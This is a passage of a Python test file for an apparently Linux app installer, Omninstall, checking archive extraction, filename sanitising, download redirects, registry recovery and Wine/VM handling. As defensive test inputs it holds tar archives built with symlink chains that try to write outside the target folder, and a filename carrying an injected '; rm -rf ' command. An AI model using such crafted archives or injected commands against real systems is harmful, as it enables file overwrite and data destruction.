    "Gentoo": ({"ID": "gentoo"}, {"emerge"}, "emerge"),
    "NixOS": ({"ID": "nixos"}, {"nix"}, "nix"),
}
ANSWERS = {
    "pacman -Ss": "extra/vlc 3.0.21-10\n    Free and open source multimedia player\nextra/vlc-plugin-ffmpeg 3.0.21-10 (vlc-plugins-all)\n    FFmpeg plugin\n",
    "pacman -Qqo": "coreutils\n", "pacman -Q": "bash 5.2.037-1\n",
    "apk search": "vlc-3.0.21-r7 - A multi-platform MPEG, VCD/DVD, and DivX player\nvlc-dev-3.0.21-r7 - (development files)\n",
    "apk info": "/bin/busybox is owned by busybox-1.37.0-r12\n", "apk list": "bash-5.2.37-r0 x86_64 {bash} (GPL-3.0-or-later) [installed]\n",
    "dnf -q": "vlc\tThe cross-platform open-source multimedia framework\nvlc-devel\tDevelopment files\n",
    "zypper -n": "S  | Name    | Summary                 | Type\n---+---------+-------------------------+--------\n   | vlc     | Graphical media player  | package\n",
    "xbps-query -Rs": "[-] vlc-3.0.21_5      Free and portable multimedia player\n",
    "xbps-query -o": "coreutils-9.5_1: /usr/bin/ls (regular file)\n", "xbps-query -p": "bash-5.2.37_1\n",
    "rpm -qf": "coreutils\n", "rpm -q": "5.2.37-1.fc43\n",
    "eopkg search": "vlc            - VLC media player\n",
    "apt-cache search": "vlc - multimedia player and streamer\nvlc-bin - binaries from VLC\n",
    "dpkg -S": "coreutils: /usr/bin/ls\n", "dpkg-query -W": "5.2.21-2ubuntu4",
}


# --------------------------------------------------------------------------- the whole-app review of 22-12 (P29): one test per bug found
class Runs(Ctx):
    """A job stand-in that writes down the commands instead of running them. `codes`: the exit code of each program."""
    def __init__(self, **codes):
        super().__init__()
        self.ran, self.codes = [], codes

    def run(self, argv, env=None, cwd=None, ok=(0,), quiet=False, stdin=None):
        self.ran.append([str(a) for a in argv])
        code = self.codes.get(os.path.basename(str(argv[0])), 0)
        if code not in ok:
            raise core.OmninstallError(f"error {code}", f"error {code}")
        return code


def exits(code=0, stdout=""):
    return lambda argv, **kw: subprocess.CompletedProcess(argv, code, stdout if kw.get("text") else stdout.encode(), b"")


class TestRevision(unittest.TestCase):
    def setUp(self):
        self.d = Path(tempfile.mkdtemp(dir=TMP))
        self.saved = core.Registry.all()
        self.addCleanup(set_registry, self.saved)

    # --- unpacking
    def test_deb_con_tamano_imposible(self):
        for size in (b"-60       ", b"1e3       ", b"          "):
            f = io.BytesIO(b"!<arch>\n" + b"debian-binary   0           0     0     100644  " + size + b"`\n")
            with self.assertRaises(core.OmninstallError):
                formats.ar_members(f)

    def test_enlaces_encadenados_que_se_salen(self):
        """Each link looks fine alone; together they leave the folder. None may stay, and nothing is written outside."""
        out = self.d / "fuera"
        link = lambda name, to: ({"name": name, "type": tarfile.SYMTYPE, "linkname": to}, None)
        for i, members in enumerate(([link("l1", "."), link("l1/d", ".."), ({"name": "d/fuera"}, b"x")],
                                     [link("e", "q/.."), link("q", "."), ({"name": "e/fuera"}, b"x")],
                                     [link("a", "b"), link("b", "c/.."), link("c", ".")],
                                     [link("p", "."), ({"name": "h", "type": tarfile.LNKTYPE, "linkname": "p/../../secreto"}, None)])):
            (self.d / "secreto").write_text("mío")
            dest = self.d / f"caja{i}"
            try:
                formats.extract_tar(tar_bytes(members), dest)
            except core.OmninstallError:
                pass
            self.assertFalse(out.exists(), i)
            for r, dirs, files in os.walk(dest):
                for n in dirs + files:
                    real = os.path.realpath(os.path.join(r, n))
                    self.assertTrue(real == str(dest) or real.startswith(str(dest) + "/"), f"{i}: {n} -> {real}")
                    if os.path.isfile(real):
                        self.assertNotEqual(Path(real).read_text(), "mío")

    @staticmethod
    def cpio(members, magic=b"070701"):
        b = b""
        for ino, (name, mode, nlink, data) in enumerate([*members, ("TRAILER!!!", 0, 1, b"")], 1):
            n = name.encode() + b"\0"
            b += magic + b"".join(b"%08X" % x for x in (7 if nlink > 1 else ino, mode, 0, 0, nlink, 0, len(data), 0, 0, 0, 0, len(n), 0)) + n
            b += b"\0" * (-len(b) % 4) + data
            b += b"\0" * (-len(b) % 4)
        return io.BytesIO(b)

    def test_cpio(self):
        big = os.urandom(3 << 20)   # bigger than what is read at once
        formats.extract_cpio(self.cpio([("./usr/bin/uno", 0o100755, 2, b""), ("./usr/bin/dos", 0o100755, 2, b"par"), ("./datos", 0o100644, 1, big), ("./l", 0o120777, 1, b"datos")]), self.d / "r")
        self.assertEqual((self.d / "r/usr/bin/uno").read_bytes(), b"par")
        self.assertEqual((self.d / "r/l").read_bytes(), big)
        with self.assertRaises(core.OmninstallError):   # the old binary format has other fields: not guessed
            formats.extract_cpio(self.cpio([("a", 0o100644, 1, b"x")], b"070707"), self.d / "s")
        cut = io.BytesIO(self.cpio([("a", 0o100644, 1, b"x" * 5000)]).getvalue()[:900])
        with self.assertRaises(core.OmninstallError):
            formats.extract_cpio(cut, self.d / "t")

    def test_no_llena_el_disco(self):
        with unittest.mock.patch.object(formats, "_budget", lambda dest: 1000), self.assertRaises(core.OmninstallError) as e:
            formats.extract_tar(tar_bytes([({"name": "a"}, b"x" * 5000)]), self.d / "r")
        self.assertIn("disco", e.exception.text["es"])

    @needs_box
    @unittest.skipUnless(formats.seven_zip(), "7z")
    def test_7z_mide_antes_y_no_acepta_a_medias(self):
        src = self.d / "a.txt"
        src.write_bytes(b"hola" * 50000)
        z = self.d / "a.7z"
        subprocess.run([formats.seven_zip(), "a", "-mx=0", str(z), str(src)], check=True, stdout=subprocess.DEVNULL)
        with unittest.mock.patch.object(formats, "_budget", lambda dest: 100_000), self.assertRaises(core.OmninstallError):
            formats.extract_7z(core.Job(core.T("x", "x"), []), z, self.d / "r")
        formats.extract_7z(core.Job(core.T("x", "x"), []), z, self.d / "r")
        self.assertEqual((self.d / "r/a.txt").read_bytes(), src.read_bytes())
        raw = bytearray(z.read_bytes())
        raw[5000] ^= 0xFF   # one damaged byte
        z.write_bytes(raw)
        with self.assertRaises(core.OmninstallError):
            formats.extract_7z(core.Job(core.T("x", "x"), []), z, self.d / "s")

    def test_archivo_danado_avisa_y_no_revienta(self):
        for name, data in (("a.msix", b"PK\3\4" + b"\0" * 40), ("a.apk", b"PK\3\4" + b"\xff" * 60), ("a.exe", b"MZ" + b"\0" * 58 + b"\x40\0\0\0PE\0\0" + b"\xff" * 30),
                           ("a.rpm", b"\xed\xab\xee\xdb" + b"\xff" * 200), ("a.pkg.tar.zst", b"\x28\xb5\x2f\xfd" + b"\xff" * 50), ("a.deb", b"!<arch>\n" + b"x" * 70)):
            p = self.d / name
            p.write_bytes(data)
            self.assertTrue(inspector.inspect(str(p))["warnings"], name)

    def test_exe_con_la_descarga_cortada(self):
        p = self.d / "setup.exe"
        opt = b"\x0b\x02" + b"\0" * 238
        head = b"MZ" + b"\0" * 58 + struct.pack("<I", 64) + b"PE\0\0" + struct.pack("<HHIIIHH", 0x8664, 1, 0, 0, 0, len(opt), 0) + opt
        head += b".text\0\0\0" + struct.pack("<IIII", 90000, 4096, 90000, 512) + b"\0" * 16
        p.write_bytes(head.ljust(512, b"\0") + b"\0" * 90000)
        self.assertEqual(inspector.inspect(str(p))["warnings"], [])
        os.truncate(p, 40000)
        self.assertIn("cort", inspector.inspect(str(p))["warnings"][0]["es"])

    # --- names and addresses
    def test_nombre_largo_conserva_la_extension(self):
        for end in (".pkg.tar.zst", ".AppImage", ".x86_64.rpm", ".exe"):
            n = core.file_slug("un nombre larguísimo; rm -rf " * 6 + end)
            self.assertTrue(n.endswith(end), n)
            self.assertLessEqual(len(n), 60)
            self.assertRegex(n, r"^[A-Za-z0-9._+-]+$")
        self.assertEqual(core.file_slug("../.."), "file")

    def test_enlaces_de_github_y_snap(self):
        seen = []
        with unittest.mock.patch.object(links, "github_routes", lambda repo, want=None: seen.append(repo) or []), contextlib.suppress(core.OmninstallError):
            links.resolve("https://github.com/jesseduffield/lazygit")
        self.assertEqual(seen, ["jesseduffield/lazygit"])   # not «jesseduffield/lazy»
        with self.assertRaises(core.OmninstallError):
            links.resolve("https://snapcraft.io/--dangerous")

    def test_redireccion_sin_cifrar(self):
        class Reply(io.BytesIO):
            def geturl(self):
                return "http://malo.example/x"
        with unittest.mock.patch.object(core.urllib.request, "urlopen", lambda *a, **k: Reply(b"x")), self.assertRaises(core.OmninstallError):
            core.fetch("https://bueno.example/x")

    def test_servidor_que_corta(self):
        def cut(*a, **k):
            raise http.client.IncompleteRead(b"")
        with unittest.mock.patch.object(core.urllib.request, "urlopen", cut), self.assertRaises(core.OmninstallError):
            core.fetch("https://bueno.example/y")

    # --- the list of installed apps
    def test_lista_danada_se_recupera(self):
        f = core.Registry.file()
        set_registry({"a": {"id": "a", "name": "A"}})
        core.Registry.put("b", name="B")
        f.write_text('{"a": {"id"')                                   # a power cut
        self.assertEqual(list(core.Registry.all()), ["a"])            # the version before
        engine = core.ENGINES / "wine-9.9"
        engine.mkdir(parents=True, exist_ok=True)
        try:
            core.drop_unused_engines(Ctx())
            self.assertTrue(engine.exists())                          # who uses it is not known: it stays
            core.Registry.put("c", name="C")
            self.assertEqual(sorted(core.Registry.all()), ["a", "c"])
            self.assertTrue(f.with_suffix(".bad").exists())           # the damaged one is set aside, not lost
        finally:
            f.with_suffix(".bad").unlink(missing_ok=True)
            shutil.rmtree(engine, ignore_errors=True)

    def test_dos_omninstall_a_la_vez(self):
        code = f"import sys; sys.dont_write_bytecode = True; sys.path.insert(0, {str(ROOT / 'backend')!r}); import core\nfor i in range(15): core.Registry.put(sys.argv[1] + str(i), name='x')"
        ps = [subprocess.Popen([sys.executable, "-c", code, k], env=os.environ) for k in "xyz"]
        self.assertEqual([p.wait(60) for p in ps], [0, 0, 0])
        self.assertEqual(sum(k[0] in "xyz" for k in core.Registry.all()), 45)

    def test_cancelar_tambien_deshace_con_ordenes(self):
        """Taking things back runs commands: a cancelled job must be able to run them."""
        mark = self.d / "deshecho"

        def step(ctx):
            ctx.undo.append(lambda: ctx.run(["touch", str(mark)]))
            ctx.cancel()
            ctx.check()
        job = core.Job(core.T("x", "x"), [core.Step(core.T("x", "x"), fn=step)])
        job.execute()
        self.assertEqual(job.state, "cancelled")
        self.assertTrue(mark.exists())

    # --- the owner's Office and anything Omninstall did not install
    def test_el_windows_de_otro_no_se_toca(self):
        mine, theirs = core.HOME / ".MiOffice", core.HOME / ".config/otra"
        for d in (mine / "drive_c/windows", theirs):
            d.mkdir(parents=True, exist_ok=True)
        set_registry({"office": {"id": "office", "name": "Office", "kind": "adopted", "prefix": str(mine)}})
        try:
            self.assertTrue(uninstaller.is_kept(mine))
            self.assertTrue(uninstaller.is_kept(mine / "drive_c/windows"))
            self.assertTrue(uninstaller.is_kept(core.HOME))           # a folder that holds it, neither
            self.assertFalse(uninstaller.is_kept(theirs))
            for p in (mine, mine / "drive_c"):
                with self.assertRaises(core.OmninstallError):
                    uninstaller.trash(p)
            self.assertTrue((mine / "drive_c/windows").is_dir())
        finally:
            shutil.rmtree(mine)
            shutil.rmtree(theirs)

    def test_parche_nunca_recomienda_el_office_ajeno(self):
        import windows
        set_registry({"o": {"id": "o", "name": "Office", "kind": "adopted", "prefix": "/x"}, "w": {"id": "w", "name": "App", "kind": "windows", "prefix": "/y"}})
        rs = windows.patch_routes({"extra": {"patch": "reg"}, "file": "a.reg", "path": "/a.reg", "name": "a", "kind": "winpatch"})
        self.assertEqual([(r.id, r.level) for r in rs if r.id.startswith("apply-")], [("apply-w", "best")])   # yours is not even offered
        for steps in (lambda: windows.patch_steps({}, core.Registry.all()["o"]), lambda: windows.component_steps(core.Registry.all()["o"], "vcredist")):
            with self.assertRaises(core.OmninstallError):
                steps()

    # --- Windows programs
    def test_carpetas_personales_nunca_toda_la_casa(self):
        home = self.d / "casa"
        (home / ".config").mkdir(parents=True)
        (home / ".config/user-dirs.dirs").write_text('XDG_DESKTOP_DIR="$HOME/"\nXDG_DOWNLOAD_DIR="$HOME/Bajadas"\nXDG_MUSIC_DIR="/"\n')
        with unittest.mock.patch.object(jail, "HOME", str(home)):
            self.assertEqual(jail.user_dirs(), [str(home / d) for d in ("Bajadas", "Documents", "Pictures", "Videos")])

    def test_carpetas_personales_sin_su_archivo(self):
        """Without user-dirs.dirs, «Descargas» was any folder: an installer opened there could see all of it."""
        import windows
        home, es = self.d / "casa2", {"Downloads": "Descargas", "Documents": "Documentos"}
        for d in (".config", "Descargas", "Documents"):
            (home / d).mkdir(parents=True)
        (home / ".config/user-dirs.locale").write_text("es_CO")
        for n in ("app.exe", "app-1.bin", "data1.cab", "contrato.pdf"):
            (home / "Descargas" / n).write_bytes(b"x")
        said = unittest.mock.Mock(gettext=lambda v: es.get(v, v))
        with unittest.mock.patch.object(jail, "HOME", str(home)), unittest.mock.patch.object(jail.gettext, "translation", return_value=said) as asked:
            self.assertEqual(jail.user_dirs(), [str(home / d) for d in ("Desktop", "Descargas", "Downloads", "Documents", "Music", "Pictures", "Videos")])
            self.assertEqual(asked.call_args[0][2], ["es_CO"])
            self.assertEqual(sorted(os.path.basename(p) for p in windows.beside(home / "Descargas/app.exe")), ["app-1.bin", "data1.cab"])

    def test_lo_que_el_instalador_necesita_al_lado(self):
        import windows
        def fill(d, *names):
            d.mkdir(parents=True, exist_ok=True)
            for n in names:
                (d / n).write_bytes(b"x")
            return d
        own = fill(self.d / "juego", "setup.exe", "data1.cab", "leeme.txt")
        self.assertEqual(windows.beside(own / "setup.exe"), [str(own)])                     # its own folder: whole
        mixed = fill(self.d / "varios", "app.exe", "app-1.bin", "foto.jpg", "clave.kdbx")
        self.assertEqual(windows.beside(mixed / "app.exe"), [str(mixed / "app-1.bin")])     # loose files: only what looks like its payload
        down = fill(core.HOME / "Downloads", "app.exe", "app-1.bin", "otra.dat", "autorun.inf", "data1.cab")
        try:
            near = windows.beside(down / "app.exe")
            self.assertEqual(sorted(map(os.path.basename, near)), ["app-1.bin", "data1.cab"])   # a personal folder is never handed whole
        finally:
            shutil.rmtree(down)
        with unittest.mock.patch.object(windows, "fs_type", lambda p: "ntfs3"):
            copy = Path(windows.runnable(Ctx(), str(own / "setup.exe")))
            self.assertEqual(sorted(p.name for p in copy.parent.iterdir()), ["data1.cab", "leeme.txt", "setup.exe"])
            self.assertEqual(windows.beside(copy), [str(copy.parent)])
            copy = Path(windows.runnable(Ctx(), str(mixed / "app.exe")))
            self.assertEqual(sorted(p.name for p in copy.parent.iterdir()), ["app-1.bin", "app.exe"])   # nothing left of the other

    def test_mono_del_motor(self):
        import windows
        dll = self.d / "lib/wine/i386-windows/appwiz.cpl"
        dll.parent.mkdir(parents=True)
        (self.d / "bin").mkdir()
        gecko, mono = "a" * 64, "0123456789abcdef" * 4
        dll.write_bytes(b"\0\0" + gecko.encode() + b"\0" + b"f" * 70 + b"\0" + mono.encode() + b"\0" + "wine-mono-9.4.0-x86.msi".encode("utf-16-le") + b"\0\0")
        self.assertEqual(windows.extras(str(self.d / "bin/wine"), "mono"), {"wine-mono-9.4.0-x86.msi": {gecko, mono}})
        ctx, asked = Runs(), []
        with unittest.mock.patch.object(windows, "download", lambda c, url, dest, digest: asked.append((url, digest)) or Path("/x.msi")), \
                unittest.mock.patch.object(windows, "box_on", lambda c: None):
            windows.add_mono(ctx, str(self.d / "bin/wine"), self.d / "pfx")
            self.assertEqual(asked[0][1], {gecko, mono})                       # never without a fingerprint
            self.assertEqual(ctx.ran[0][ctx.ran[0].index("--") + 1:], [str(self.d / "bin/wine"), "msiexec", "/i", "/x.msi", "/qn"])    # in the box
            (self.d / "pfx/drive_c/windows/mono").mkdir(parents=True)
            windows.add_mono(ctx, str(self.d / "bin/wine"), self.d / "pfx")    # it is there: nothing to do
            self.assertEqual(len(asked), 1)

    def test_abrir_algo_que_ya_no_esta(self):
        """P53: the file of an app was deleted by hand: «Open» said «Internal error: FileNotFoundError», and with a Windows program, nothing."""
        d = Path(tempfile.mkdtemp(prefix="omninstall-test-"))
        self.addCleanup(shutil.rmtree, d, True)
        (d / "sin permiso.AppImage").write_bytes(b"\x7fELF")
        with unittest.mock.patch.object(core, "HOME", d):
            for argv, name in (([d / "nota.AppImage"], "nota.AppImage"), (["/usr/bin/env", "wine", d / "c/nota.exe", "/S"], "nota.exe"),
                               (["/no/hay/tal"], "tal"), ([d / "sin permiso.AppImage"], "sin permiso.AppImage")):
                with self.assertRaises(core.OmninstallError) as e:
                    core.launch(argv)
                self.assertIn(f"«{name}»", str(e.exception))
            core.launch(["sh", "-c", 'echo "$1" > "$HOME/ok"', "x", "/S"], {"HOME": d})   # what is not a file of yours is left alone
            for _ in range(50):
                if (d / "ok").is_file() and (d / "ok").read_text():
                    break
                time.sleep(.1)
            self.assertEqual((d / "ok").read_text(), "/S\n")

    def test_motor_web_junto_a_wine(self):
        """Every Windows was made with its web engine off: Adobe's installer and all that draws its windows with a web page came out blank."""
        import windows
        wine = self.d / "wine-11.23/bin/wine"
        sums = {"i386": ("x86", "a" * 64), "x86_64": ("x86_64", "b" * 64)}
        for d, (arch, h) in sums.items():
            dll = self.d / f"wine-11.23/lib/wine/{d}-windows/appwiz.cpl"
            dll.parent.mkdir(parents=True)
            dll.write_bytes(b"\0" + h.encode() + b"\0" + f"wine-gecko-2.47.4-{arch}.msi".encode("utf-16-le") + b"\0\0")
        share, asked, fail = self.d / "wine-11.23/share/wine/gecko", [], []

        def get(c, url, dest, digest):
            asked.append((url, digest))
            if fail:
                raise core.OmninstallError("sin red", "no network")
            core.DOWNLOADS.mkdir(parents=True, exist_ok=True)
            dest.write_bytes(b"msi")
            return dest
        for k, v in (("download", get), ("box_on", lambda c: None), ("ENGINES", self.d), ("settle", lambda *a: None)):
            p = unittest.mock.patch.object(windows, k, v)
            p.start()
            self.addCleanup(p.stop)
        steps = lambda c: [e[e.index("--") + 2:] for e in c.ran if "--" in e]   # noqa: E731
        over = []

        class Windows(Runs):
            def run(self, argv, env=None, **k):
                over.append((env or {}).get("WINEDLLOVERRIDES", ""))
                (pfx / "system.reg").write_text("x" if "mshtml=d" in over[-1] else f"[CLSID\\\\{{{windows.WEB_CLASS.upper()}}}]")
                return super().run(argv, **k)
        pfx = self.d / "pfx"
        fail.append(1)
        windows.make_prefix(Windows(), pfx, str(wine))                         # without network the program is installed all the same…
        self.assertIn("mshtml=d", over[0])                                     # …and Wine does not stop to ask for what is missing
        self.assertFalse(share.exists())
        fail.clear()
        c = Windows()
        windows.make_prefix(c, pfx, str(wine))                                 # the next time, that same Windows gets it
        self.assertEqual(steps(c), [["wineboot", "-u"]])
        self.assertNotIn("mshtml", over[-1])
        self.assertEqual(c.undo, [])                                           # it was there before: a failure does not take it away
        self.assertEqual(sorted(p.name for p in share.iterdir()), ["wine-gecko-2.47.4-x86.msi", "wine-gecko-2.47.4-x86_64.msi"])
        self.assertEqual({u.rsplit("-", 1)[1]: d for u, d in asked[1:]}, {"x86.msi": {"a" * 64}, "x86_64.msi": {"b" * 64}})
        n, c = len(asked), Windows()
        windows.make_prefix(c, pfx, str(wine))
        self.assertEqual((len(asked), c.ran), (n, []))                         # all there: nothing to do
        c = Windows()
        windows.make_prefix(c, self.d / "office", str(wine), "win32", "win7")  # Office's own too: without it nobody could sign in
        self.assertNotIn("mshtml", over[-1])

    def test_parche_dentro_de_la_jaula(self):
        import windows
        f = self.d / "a.reg"
        f.write_text("REGEDIT4")
        ctx = Runs()
        with unittest.mock.patch.object(windows, "box_on", lambda c: None), unittest.mock.patch.object(windows, "sandbox", lambda p, files=(): ["JAULA", *files, "--"]):
            windows.patch_steps({"extra": {"patch": "reg"}, "path": str(f)}, {"id": "a", "name": "A", "wine": "/w/wine", "prefix": str(self.d)})[0].fn(ctx)
        self.assertEqual(ctx.ran[0], ["JAULA", str(f), "--", "/w/wine", "regedit", "/S", str(f)])

    def test_la_maquina_virtual_que_no_arranca_se_dice(self):
        import windows
        start = next(s for s in windows.vm_steps({"name": "x", "file": "x", "path": "/x"}) if "Arrancar" in str(s.title)).fn
        states = []
        for name, new in (("vm_state", lambda n=None: states.pop(0) if len(states) > 1 else states[0]), ("vm_port", lambda *a: 8006), ("has_image", lambda i: True),
                          ("ram_gb", lambda what="MemTotal": 12 if what == "MemTotal" else 4.7), ("which", lambda *n: "podman"), ("containers", set)):
            p = unittest.mock.patch.object(windows, name, new)
            p.start()
            self.addCleanup(p.stop)
        with unittest.mock.patch.object(windows.time, "sleep", lambda s: None):
            states[:] = ["", "running", "exited"]
            ctx = Runs()
            with self.assertRaises(core.OmninstallError):
                start(ctx)
            self.assertEqual([a[1] for a in ctx.ran], ["run", "logs"])          # what it said is in the console
            self.assertEqual(len(ctx.undo), 1)
            states[:] = ["", "running"]
            ctx = Runs()
            start(ctx)
            self.assertIn("4.7 GB", ctx.notes[0]["es"])                         # little free memory: said, not a surprise
            self.assertIn("RAM_SIZE=6G", ctx.ran[0])
            self.assertTrue(any(a.startswith("LANGUAGE=") for a in ctx.ran[0]))

    WAYS = {"exe": {}, "msi": {}, "winzip": {"setup": None, "programs": ["a.exe"]}, "iso": {"setup": None, "programs": []}, "msix": {}, "winscript": {}, "winpatch": {"patch": "reg"}}

    def test_todo_archivo_de_windows_tiene_salida(self):
        """P47: whatever fails or is missing, a Windows file always has one more way, one click away."""
        import windows
        self.assertEqual({k for k, f in inspector.FAMILY.items() if f == "windows"} - {"dos"}, set(self.WAYS))
        for kind, extra in self.WAYS.items():
            card = {"name": "Notas", "version": "1", "kind": kind, "family": "windows", "file": f"notas.{kind}", "path": "/x", "bytes": 1, "arch": "", "extra": dict(extra), "trust": {"level": "unknown"}}
            for no_wine in (None, core.T("sin Wine", "no Wine")):
                with unittest.mock.patch.object(windows, "why_no_wine", lambda no_wine=no_wine: no_wine), unittest.mock.patch.object(windows, "vm_why", lambda *a, **k: None), \
                        unittest.mock.patch.object(windows, "ARCH", "x86_64"):
                    ways = windows.routes(card)
                    last = ways[-1]
                    self.assertEqual((last.id, last.why, links.automatic(last)), ("vm", None, False), kind)
                    self.assertEqual(last.level == "best", all(r.why for r in ways[:-1]), kind)   # the advised one when it is the only one
                    alt = server.other_way("s1", card, ways[0].id, ways)
                    self.assertEqual((alt["subject"], alt["route"], alt["why"], alt["danger"]), ("s1", "vm", None, False))
                    self.assertIsNone(server.other_way("s1", card, "vm", ways))
        self.assertIsNone(server.other_way("s1", {**card, "family": "linux"}, "deb", ways))
        j = core.Job(core.T("x", "x"), [core.Step(core.T("x", "x"), fn=lambda ctx: 1 / 0)])
        j.alt = alt
        self.assertIsNone(j.view()["alt"])
        j.execute()
        self.assertEqual((j.state, j.view()["alt"]), ("failed", alt))

    def test_instalar_o_ejecutar(self):
        """P48: what each Windows file offers: install it, run it, or both."""
        import windows

        def ways(kind, file, arch="", **extra):
            with unittest.mock.patch.object(windows, "why_no_wine", lambda: None), unittest.mock.patch.object(windows, "ARCH", "x86_64"):
                res = windows.routes({"name": "Notas", "version": "1", "kind": kind, "file": file, "path": "/x/" + file, "bytes": 1, "arch": arch, "extra": extra})
            return [(r.id, r.run) for r in res if r.id not in ("vm", "bottles")], next(r.id for r in res if links.automatic(r))
        self.assertEqual(ways("exe", "notas.exe", installer=None), ([("wine", True)], "wine"))
        self.assertEqual(ways("exe", "notas-setup.exe", installer=None), ([("wine", False), ("run", True)], "wine"))
        self.assertEqual(ways("exe", "notas.exe", installer="nsis"), ([("wine", False), ("run", True), ("wine-manual", False)], "wine"))
        self.assertEqual(ways("exe", "Notas-Portable-1.0.exe", installer="nsis"), ([("run", True), ("wine", False), ("wine-manual", False)], "run"))
        self.assertEqual(ways("exe", "NotasPortable_1.0.paf.exe", installer="nsis")[1], "wine")
        self.assertEqual(ways("exe", "cc.exe", installer="icarus")[0], [("wine", False)])
        self.assertEqual(ways("msi", "notas.msi"), ([("wine", False)], "wine"))
        self.assertEqual(ways("winzip", "notas.zip", setup=None, programs=["notas.exe"]), ([("wine", True)], "wine"))
        self.assertEqual(ways("winzip", "notas.zip", setup="setup.exe", programs=["notas.exe"]), ([("wine", False), ("run-1", True)], "wine"))
        self.assertEqual(ways("iso", "notas.iso", setup=None, programs=["a.exe", "b.exe", "c.exe", "d.exe"]), ([("wine", True), ("run-1", True), ("run-2", True), ("run-3", True)], "wine"))
        self.assertEqual(ways("iso", "notas.iso", setup="setup.exe", programs=[]), ([("wine", False)], "wine"))
        self.assertEqual(ways("iso", "notas.iso"), ([("wine", False)], "wine"))    # 7-Zip is not here yet: it is looked at when it is opened

    def vm(self, **more):
        """The real Windows without a container: what is under test is what it is given."""
        import windows
        home = self.d / "casa"
        home.mkdir(exist_ok=True)
        for name, new in {"HOME": home, "DATA": home / "data", "which": lambda *n: "/usr/bin/podman", "vm_state": lambda n=None: "running", "vm_port": lambda *a: 8006, "launch": lambda argv: None, "containers": set, **more}.items():
            p = unittest.mock.patch.object(windows, name, new)
            p.start()
            self.addCleanup(p.stop)
        self.addCleanup(core.Registry.drop, "vm.windows")
        return windows, home / "Omninstall-Windows", home / "data" / windows.VM_NAME

    def test_el_windows_de_verdad_abre_solo_tu_archivo(self):
        windows, share, store = self.vm()
        src = self.d / "bajado"
        src.mkdir()
        for n in ("Juego: año.iso", "setup.exe", "setup-1.bin", "personal.txt"):
            (src / n).write_text(n)

        def open_in_windows(**card):
            steps, ctx = windows.vm_steps({"name": "x", "extra": {}, **card}), Runs()
            for s in steps:
                s.fn(ctx)
            orders = sorted((share / ".omninstall").glob("*")) if (share / ".omninstall").is_dir() else []
            return ctx, [json.loads(o.read_text("ascii")) for o in orders]
        ctx, orders = open_in_windows(kind="iso", file="Juego: año.iso", path=str(src / "Juego: año.iso"), extra={"setup": None, "programs": ["App/x.exe"]})
        self.assertEqual(orders, [{"files": ["Juego_ año.iso"], "run": "App\\x.exe"}])
        self.assertTrue((share / "Juego_ año.iso").is_file())
        self.assertIn("se está instalando solo", ctx.result["message"]["es"])
        self.assertIn("se abrirá allí solo", ctx.result["message"]["es"])
        for f in ("install.bat", "omninstall.ps1"):
            data = (store / "oem" / f).read_bytes()
            self.assertTrue(data.isascii() and data.count(b"\r\n") == data.count(b"\n") > 2, f)
        ctx, orders = open_in_windows(kind="exe", file="setup.exe", path=str(src / "setup.exe"))
        self.assertEqual(orders[-1], {"files": ["setup.exe", "setup-1.bin"], "run": None})    # with the pieces that it needs, and nothing of yours
        self.assertEqual(sorted(p.name for p in share.iterdir()), [".omninstall", "Juego_ año.iso", "setup-1.bin", "setup.exe"])
        self.assertNotIn("se está instalando", ctx.result["message"]["es"])
        # a Windows from before this version has nobody inside who opens it: said
        shutil.rmtree(store / "oem")
        shutil.rmtree(share / ".omninstall")
        ctx, orders = open_in_windows(kind="msi", file="setup.exe", path=str(src / "setup.exe"))
        self.assertEqual(orders, [])
        self.assertIn("ábrelo desde ahí", ctx.result["message"]["es"])
        # that Windows writes in the shared folder: a link left there leads nowhere
        out_ = self.d / "mio.txt"
        out_.write_text("mio")
        (store / "start.sh").unlink()
        (store / "start.sh").symlink_to(out_)
        (share / "setup.exe").unlink()
        (share / "setup.exe").symlink_to(out_)
        open_in_windows(kind="exe", file="setup.exe", path=str(src / "setup.exe"))
        self.assertEqual((out_.read_text(), (share / "setup.exe").read_text()), ("mio", "setup.exe"))
        self.assertEqual((store / "start.sh").read_text(), windows.VM_HOOK)

    def test_lo_que_envias_a_un_windows_encendido_se_ve_al_momento(self):
        """Samba 4.22 lets Windows keep the list of the shared folder: a file sent while it was on opened six minutes later."""
        windows, share, store = self.vm()
        ran, states = [], [""]
        with unittest.mock.patch.object(windows, "vm_state", lambda n=None: states.pop() if states else "running"), unittest.mock.patch.object(windows, "has_image", lambda i: True), \
                unittest.mock.patch.object(windows, "ram_gb", lambda *a: 12), unittest.mock.patch.object(windows.time, "sleep", lambda s: None):
            for s in windows.vm_steps({"name": "x", "file": "x", "path": str(self.d / "x"), "extra": {}, "kind": "exe"})[:2]:
                (self.d / "x").write_text("x")
                ctx = Runs()
                s.fn(ctx)
                ran += ctx.ran
        self.assertIn(f"{store / 'start.sh'}:/run/start.sh:ro,Z", ran[0])                # the hook that dockur documents
        own = [a.rsplit(":", 1)[1] for a in ran[0] if a.startswith(str(self.d))]
        self.assertEqual((len(own), {o.split(",")[-1] for o in own}), (4, {"Z"}), ran[0])   # Fedora: without the label it cannot read any
        # as dockur does: it loads the hook with its own strictness and starts Samba by name
        fake = self.d / "smb"
        fake.mkdir()
        for old in (False, True):   # an older Samba does not know the option: it starts all the same
            (fake / "smbd").write_text(f'#!/bin/sh\necho "$*" >> {fake}/log\ncase "$*" in *leases*) exit {int(old)};; esac\n')
            (fake / "smbd").chmod(0o755)
            (fake / "log").write_text("")
            subprocess.run(["bash", "-c", f'set -Eeuo pipefail; cd {shlex.quote(str(store))}; . start.sh; go() {{ "$@"; }}; go smbd -l /var/log/samba'], check=True, timeout=20,
                           env={**os.environ, "PATH": f"{fake}:{store}:{os.environ['PATH']}"})
            self.assertEqual((fake / "log").read_text().splitlines(), ["--option=smb3 directory leases = no -l /var/log/samba", *["-l /var/log/samba"] * old])

    def test_tu_iso_de_windows_con_dos_puntos_en_el_nombre(self):
        import csv
        import windows
        self.assertEqual(windows.lend("/d/Win 11, es.iso", "/boot.iso"), ["-v", "/d/Win 11, es.iso:/boot.iso:ro,z"])
        for path in ("/d/Win: 11.iso", '/d/Win: 11, "es".iso'):
            how, what = windows.lend(path, "/boot.iso")
            self.assertEqual((how, next(csv.reader([what]))), ("--mount", ["type=bind", f"source={path}", "target=/boot.iso", "readonly"]))   # Podman and Docker read it as CSV

    def test_el_windows_de_verdad_que_ya_esta_no_pide_40_gb(self):
        windows, _share, store = self.vm(ARCH="x86_64", kvm=lambda: True, ram_gb=lambda *a: 12, free_gb=lambda *a: 9)
        if not os.path.exists("/dev/kvm"):
            self.skipTest("no /dev/kvm")
